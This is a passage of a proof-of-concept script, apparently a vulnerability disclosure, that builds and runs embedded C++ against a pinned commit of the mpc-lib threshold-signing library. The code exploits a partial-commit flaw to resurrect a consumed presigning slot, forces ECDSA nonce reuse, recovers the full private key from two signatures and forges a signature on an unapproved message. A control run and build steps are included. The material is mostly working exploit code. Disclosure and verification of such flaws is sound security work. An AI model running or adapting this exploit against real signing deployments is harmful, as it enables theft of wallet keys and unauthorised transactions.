    signing_pair second_sig = sign_and_complete(services, key_id, type, start, signing_protocol_version);
    ck(verify_signature(algebra, pubkey, second_sig.msg, second_sig.sig),
       "second signature on msg_2 verifies under the keygen public key (r=%s)",
       hexstr(second_sig.sig.r, sizeof(second_sig.sig.r)).c_str());
    if (EC_GROUP* og = openssl_group(type))
    {
        if (EC_GROUP_order_bits(og) == 256)
            ck(openssl_verify_group(og, pubkey, second_sig.msg, second_sig.sig), "second signature verifies with OpenSSL too");
        EC_GROUP_free(og);
    }

    bool same_r = memcmp(first_sig.sig.r, second_sig.sig.r, sizeof(first_sig.sig.r)) == 0;
    if (signing_protocol_version < MPC_RAND_R_VERSION)
    {
        ck(same_r, "both signatures use the SAME r (%s) => same nonce", hexstr(first_sig.sig.r, sizeof(first_sig.sig.r)).c_str());
        ck(memcmp(first_sig.sig.s, second_sig.sig.s, sizeof(first_sig.sig.s)) != 0, "the two s values differ (different messages)");
    }
    else
    {
        ck(!same_r, "at protocol_version %d (>= MPC_RAND_R_VERSION) r differs per message: r1=%s r2=%s",
           signing_protocol_version, hexstr(first_sig.sig.r, sizeof(first_sig.sig.r)).c_str(),
           hexstr(second_sig.sig.r, sizeof(second_sig.sig.r)).c_str());
        ck(memcmp(first_sig.sig.s, second_sig.sig.s, sizeof(first_sig.sig.s)) != 0, "the two s values differ");
    }

    // ---- key recovery ----
    note("m1 = %s", hexstr(first_sig.msg, sizeof(first_sig.msg)).c_str());
    note("s1 = %s", hexstr(first_sig.sig.s, sizeof(first_sig.sig.s)).c_str());
    note("m2 = %s", hexstr(second_sig.msg, sizeof(second_sig.msg)).c_str());
    note("s2 = %s", hexstr(second_sig.sig.s, sizeof(second_sig.sig.s)).c_str());
    note("A slot k = %s", hexstr(first_publish.k.data, sizeof(first_publish.k.data)).c_str());
    note("B slot k = %s", hexstr(b_slot_copy.k.data, sizeof(b_slot_copy.k.data)).c_str());
    std::vector<uint8_t> recovered;
    if (signing_protocol_version < MPC_RAND_R_VERSION)
        recovered = recover_key_same_nonce(algebra, first_sig.msg, second_sig.msg, first_sig.sig.r,
                                           first_sig.sig.s, second_sig.sig.s, pubkey);
    else
        // R comes from the MALICIOUS PEER's own copy (identical to A's, asserted above), never
        // from A's store, so the recovery uses only values available to the attacker.
        recovered = recover_key_random_r(algebra, b_slot_copy.R.data, pubkey, first_sig.msg, second_sig.msg,
                                         first_sig.sig.r, second_sig.sig.r, first_sig.sig.s, second_sig.sig.s);

    std::string recovered_hex = hexstr(recovered);
    std::string real_hex = hexstr(real_private_key);
    note("recovered private key : %s", recovered.empty() ? "<none>" : recovered_hex.c_str());
    note("keygen private key    : %s", real_hex.c_str());
    note("A's share              : %s", share_a.c_str());
    note("B's share              : %s", share_b.c_str());

    ck(!recovered.empty(), "a key was recovered from the two signatures");
    if (!recovered.empty())
    {
        ck(recovered_hex == real_hex, "RECOVERED KEY == the real private key (sum of both parties' keygen shares)");
        ck(recovered_hex != share_a && recovered_hex != share_b,
           "the recovered value is the full private key, not either party's share");
        elliptic_curve256_scalar_t xs;
        memcpy(xs, recovered.data(), sizeof(xs));
        elliptic_curve256_point_t pub;
        algebra->generator_mul(algebra, &pub, &xs);
        ck(point_equal(pub, pubkey), "recovered key maps to the keygen public key");

        char tagbuf[192];
        snprintf(tagbuf, sizeof(tagbuf),
                 "F-24 rogue message, never signed by anyone (%s, pool slot %u)", label, start);
        const bool bits256 = openssl_curve_nid(type) != 0;
        ck(forge_and_verify(algebra, type, recovered, pubkey, tagbuf),
           bits256 ? "a THIRD message never approved by the honest party was signed offline with the recovered key; OpenSSL ECDSA_do_verify accepts it"
                   : "a THIRD message never approved by the honest party was signed offline with the recovered key; mpc-lib's verifier accepts it (OpenSSL cannot check 252-bit-order ECDSA, see the note above)");
    }
}

// ============================================================================================
//  Control batch: identical flow, but the store completes; no resurrection on retry.
// ============================================================================================
static void run_control(std::map<uint64_t, std::unique_ptr<offline_siging_info>>& services,
                        const elliptic_curve256_algebra_ctx_t* algebra, const std::string& key_id,
                        cosigner_sign_algorithm type, const elliptic_curve256_point_t& pubkey,
                        uint32_t start, uint32_t total, int signing_protocol_version)
{
    printf("\n----------------------------------------------------------------------------------------------\n");
    printf(" CONTROL: same flow WITHOUT the mid-batch rejection (batch of 2 at pool index %u)\n", start);
    printf("----------------------------------------------------------------------------------------------\n");

    preprocessing_result pre = run_preprocessing(services, key_id, start, 2, total);
    note("request_id = %s", pre.request_id.c_str());

    std::string key_id_b;
    services.at(MALICIOUS_B)->signing_service.store_presigning_data(
        pre.request_id, deltas_for_peer(pre, HONEST_A, false), key_id_b);
    ck(key_id_b == key_id, "B stored its presigning batch");

    std::string key_id_a;
    bool store_ok = false;
    try
    {
        services.at(HONEST_A)->signing_service.store_presigning_data(
            pre.request_id, deltas_for_peer(pre, MALICIOUS_B, false), key_id_a);
        store_ok = true;
    }
    catch (const std::exception& e)
    {
        note("A's valid store threw: %s", e.what());
    }
    ck(store_ok && key_id_a == key_id, "A.store_presigning_data() completes normally (no partial commit)");

    preprocessing_persistency& a_pers = services.at(HONEST_A)->persistency;
    ck(a_pers.has_presigning_slot(key_id, start) && a_pers.has_presigning_slot(key_id, start + 1),
       "both slots of the batch are published");
    ck(!a_pers.has_temporary_metadata(pre.request_id) && !a_pers.has_temporary_data(pre.request_id, start),
       "temporary preprocessing data is deleted by the successful store");

    signing_pair sig = sign_and_complete(services, key_id, type, start, signing_protocol_version);
    ck(verify_signature(algebra, pubkey, sig.msg, sig.sig), "the signature from the control batch verifies");
    ck(!a_pers.has_presigning_slot(key_id, start), "slot %u is consumed by signing", start);

    // the attack retry: same request_id and the same (now stale) deltas
    bool retry_threw = false;
    try
    {
        std::string key_id_retry;
        services.at(HONEST_A)->signing_service.store_presigning_data(
            pre.request_id, deltas_for_peer(pre, MALICIOUS_B, false), key_id_retry);
    }
    catch (const cosigner_exception& e)
    {
        retry_threw = true;
        note("retry threw as expected: code=%d \"%s\"", (int)e.error_code(), e.what());
    }
    ck(retry_threw, "CONTROL: the retry of the SAME request_id is rejected (no resurrection)");
    ck(!a_pers.has_presigning_slot(key_id, start), "CONTROL: slot %u stays consumed", start);

    bool sign_threw = false;
    try
    {
        signing_data retry_data;
        memset(retry_data.chaincode, 0, sizeof(retry_data.chaincode));
        signing_block_data retry_block;
        elliptic_curve256_scalar_t retry_msg;
        random_message(retry_msg);
        retry_block.data.assign(retry_msg, retry_msg + sizeof(retry_msg));
        retry_data.blocks.push_back(retry_block);
        std::vector<recoverable_signature> more;
        services.at(HONEST_A)->signing_service.ecdsa_sign(
            key_id, random_id(), retry_data, "", std::set<std::string>{std::to_string(HONEST_A), std::to_string(MALICIOUS_B)},
            std::set<uint64_t>{HONEST_A, MALICIOUS_B}, start, signing_protocol_version, more);
    }
    catch (const cosigner_exception& e)
    {
        sign_threw = true;
        note("re-signing the consumed slot threw as expected: code=%d \"%s\"", (int)e.error_code(), e.what());
    }
    ck(sign_threw, "CONTROL: A cannot sign again from the consumed slot (no second signature)");
}

// ============================================================================================
//  One full scenario on one curve: keygen, attack (legacy same-r), optional randomised-R
//  attack, control.
// ============================================================================================
static void run_scenario(cosigner_sign_algorithm type, const char* curve_name, bool with_random_r)
{
    printf("\n==============================================================================================\n");
    printf(" Curve %s (algorithm %d)\n", curve_name, (int)type);
    printf("==============================================================================================\n");

    std::unique_ptr<elliptic_curve256_algebra_ctx_t, void(*)(elliptic_curve256_algebra_ctx_t*)> algebra(
        create_algebra(type), elliptic_curve256_algebra_ctx_free);
    if (!algebra)
        throw std::runtime_error(std::string("cannot create algebra for ") + curve_name);

    // ---------------- genuine CMP ECDSA keygen (rounds 1-5) ----------------
    const std::string key_id = "f24-key-" + random_id();
    std::map<uint64_t, setup_persistency> players;
    players[HONEST_A];
    players[MALICIOUS_B];

    elliptic_curve256_point_t pubkey;
    try
    {
        generate_key(players, type, key_id, pubkey);
    }
    catch (const std::exception& e)
    {
        throw std::runtime_error(std::string("keygen failed: ") + e.what());
    }
    ck(true, "genuine 2-of-2 CMP %s key generated (key_id=%s)", curve_name, key_id.c_str());
    note("public key: %s", hexstr(pubkey, algebra->point_size(algebra.get())).c_str());

    std::string share_a = players.at(HONEST_A).dump_key(key_id);
    std::string share_b = players.at(MALICIOUS_B).dump_key(key_id);
    std::vector<uint8_t> real_private_key = sum_shares(algebra.get(), players, key_id);
    note("A's share : %s", share_a.c_str());
    note("B's share : %s", share_b.c_str());
    note("sum of shares (private key): %s", hexstr(real_private_key).c_str());
    {
        elliptic_curve256_scalar_t xs;
        memcpy(xs, real_private_key.data(), sizeof(xs));
        elliptic_curve256_point_t pub;
        ck(algebra->generator_mul(algebra.get(), &pub, &xs) == ELLIPTIC_CURVE_ALGEBRA_SUCCESS && point_equal(pub, pubkey),
           "sum of the two keygen shares maps to the keygen public key");
    }

    std::map<uint64_t, std::unique_ptr<offline_siging_info>> services;
    services.emplace(HONEST_A, std::make_unique<offline_siging_info>(HONEST_A, players.at(HONEST_A)));
    services.emplace(MALICIOUS_B, std::make_unique<offline_siging_info>(MALICIOUS_B, players.at(MALICIOUS_B)));

    uint32_t next = 0;
    uint32_t attack_start = next; next += 2;
    uint32_t randr_start = 0;
    if (with_random_r) { randr_start = next; next += 2; }
    uint32_t control_start = next; next += 2;
    const uint32_t total = next;

    run_attack(services, algebra.get(), key_id, type, pubkey, real_private_key, share_a, share_b,
               attack_start, total, 7 /* MPC_STARK_VERSION, < MPC_RAND_R_VERSION */,
               "ATTACK (legacy signing path, same r)");

    if (with_random_r)
        run_attack(services, algebra.get(), key_id, type, pubkey, real_private_key, share_a, share_b,
                   randr_start, total, MPC_PROTOCOL_VERSION,
                   "ATTACK (current protocol version, randomised R)");

    run_control(services, algebra.get(), key_id, type, pubkey, control_start, total, 7);
}

int main(int argc, char** argv)
{
    bool all_curves = true;
    for (int i = 1; i < argc; ++i)
    {
        if (std::string(argv[i]) == "--only-secp256k1")
            all_curves = false;
        else if (std::string(argv[i]) == "--all-curves")
            all_curves = true;
        else if (std::string(argv[i]) == "-h" || std::string(argv[i]) == "--help")
        {
            printf("usage: %s [--only-secp256k1 | --all-curves]\n", argv[0]);
            printf("  default: every curve runs legacy version 7 (same r), current version %d (randomised R)\n", MPC_PROTOCOL_VERSION);
            printf("           and the control; curves: secp256k1, secp256r1, stark\n");
            return 0;
        }
        else
        {
            fprintf(stderr, "unknown argument %s\n", argv[i]);
            return 2;
        }
    }

    printf("==============================================================================================\n");
    printf(" F-24 PoC - mpc-lib @ 00ae08b7f1bdbb887aedece384aca2f942aae432 (unmodified)\n");
    printf(" non-atomic partial commit in store_presigning_data -> presigning slot resurrection\n");
    printf("==============================================================================================\n");

    try
    {
        run_scenario(ECDSA_SECP256K1, "secp256k1", true);
        if (all_curves)
        {
            run_scenario(ECDSA_SECP256R1, "secp256r1", true);
            run_scenario(ECDSA_STARK, "stark", true);
        }
    }
    catch (const std::exception& e)
    {
        fprintf(stderr, "HARNESS ERROR: %s\n", e.what());
        return 2;
    }

    printf("\n==============================================================================================\n");
    if (g_failures == 0)
        printf(" RESULT: %d/%d checks passed - F-24 reproduced: the partial commit resurrects a consumed\n"
               "         presigning slot and leaks the full ECDSA private key through nonce reuse.\n",
               g_checks, g_checks);
    else
        printf(" RESULT: %d/%d checks FAILED - the claimed chain did NOT fully reproduce (see the [FAIL] lines).\n",
               g_failures, g_checks);
    printf("==============================================================================================\n");
    return g_failures == 0 ? 0 : 1;
}
__F24_EMBEDDED_CPP__

for f in CMakeLists.txt poc_f24.cpp; do
    if cmp -s "$BUILD/poc-src/$f.tmp" "$BUILD/poc-src/$f"; then rm -f "$BUILD/poc-src/$f.tmp"; else mv -f "$BUILD/poc-src/$f.tmp" "$BUILD/poc-src/$f"; fi
done

if [ -n "$EMIT" ]; then
    cp "$BUILD/poc-src/poc_f24.cpp" "$EMIT" || die "cannot write $EMIT"
    printf 'PoC source written to %s\n' "$EMIT"
    exit 0
fi

# ---------------------------------------------------------------- [1/3] source --------------
printf '[1/3] source\n'
if [ -z "$REPO" ]; then
    REPO="$WORK/mpc-lib"
    git init -q "$REPO" >/dev/null 2>&1 || die "git init failed"
    git -C "$REPO" remote add origin "$REPO_URL"
    if ! git -C "$REPO" fetch -q --depth 1 origin "$COMMIT" >"$WORK/fetch.log" 2>&1; then
        git -C "$REPO" fetch -q origin >>"$WORK/fetch.log" 2>&1 \
            || { show_log "$WORK/fetch.log" 15; die "cannot fetch $REPO_URL (offline?). Use --repo DIR to point at an existing checkout."; }
    fi
    git -C "$REPO" checkout -q --detach "$COMMIT" 2>/dev/null || git -C "$REPO" checkout -q --detach FETCH_HEAD
fi
[ -f "$REPO/src/common/cosigner/cmp_ecdsa_offline_signing_service.cpp" ] || die "$REPO is not a checkout of fireblocks/mpc-lib"
HEAD_SHA="$(git -C "$REPO" rev-parse HEAD)"
[ "$HEAD_SHA" = "$COMMIT" ] || die "the checkout is at $HEAD_SHA; this PoC targets $COMMIT"
[ -z "$(git -C "$REPO" status --porcelain --untracked-files=no)" ] || die "the checkout has local modifications; the PoC must run against the unmodified source"
printf '  %s\n  commit %s - working tree clean, the library is NOT modified\n' "$REPO_URL" "$HEAD_SHA"

# ---------------------------------------------------------------- [2/3] build ---------------
printf '[2/3] build the unmodified library and the PoC\n'
# On macOS the Homebrew OpenSSL is not in the default search path.
if [ -z "${OPENSSL_ROOT_DIR:-}" ] && command -v brew >/dev/null 2>&1; then
    for candidate in openssl@3 openssl; do
        prefix="$(brew --prefix "$candidate" 2>/dev/null || true)"
        if [ -n "$prefix" ] && [ -d "$prefix/include" ]; then export OPENSSL_ROOT_DIR="$prefix"; break; fi
    done
fi
[ -n "$JOBS" ] || JOBS="$(getconf _NPROCESSORS_ONLN 2>/dev/null || echo 4)"
GEN=()
if command -v ninja >/dev/null 2>&1; then GEN=(-G Ninja); fi

# (a --build directory may be reused: the embedded project always lives at the same path)
if ! cmake -S "$BUILD/poc-src" -B "$BUILD" ${GEN[@]+"${GEN[@]}"} -DMPC_LIB_SRC="$REPO" -DCMAKE_BUILD_TYPE=RelWithDebInfo >"$BUILD/configure.log" 2>&1; then
    show_log "$BUILD/configure.log" 40
    die "cmake configure failed — see the log above (on macOS without Homebrew OpenSSL set OPENSSL_ROOT_DIR)"
fi
START="$(date +%s)"
if ! cmake --build "$BUILD" --target poc_f24 -j "$JOBS" >"$BUILD/build.log" 2>&1; then
    show_log "$BUILD/build.log" 60
    die "build failed"
fi
STEPS="$(grep -c -E '^\[ *([0-9]+/[0-9]+|[0-9]+%)\]' "$BUILD/build.log" || true)"
printf '  done in %ss (%s build steps, jobs=%s)\n' "$(( $(date +%s) - START ))" "$STEPS" "$JOBS"

# ---------------------------------------------------------------- [3/3] run -----------------
printf '[3/3] run the PoC\n'
set +e
"$BUILD/poc_f24" ${POC_ARGS[@]+"${POC_ARGS[@]}"}
RC=$?
set -e

# the run must not have touched the source checkout
if [ -n "$(git -C "$REPO" status --porcelain --untracked-files=no)" ]; then
    git -C "$REPO" status --porcelain --untracked-files=no >&2
    die "the source checkout was modified during the run"
fi
printf '\nsource checkout still unmodified (git status --porcelain is empty)\n'
printf 'PoC exit code: %s   (0 = every check passed, 1 = a check failed)\n' "$RC"
exit "$RC"
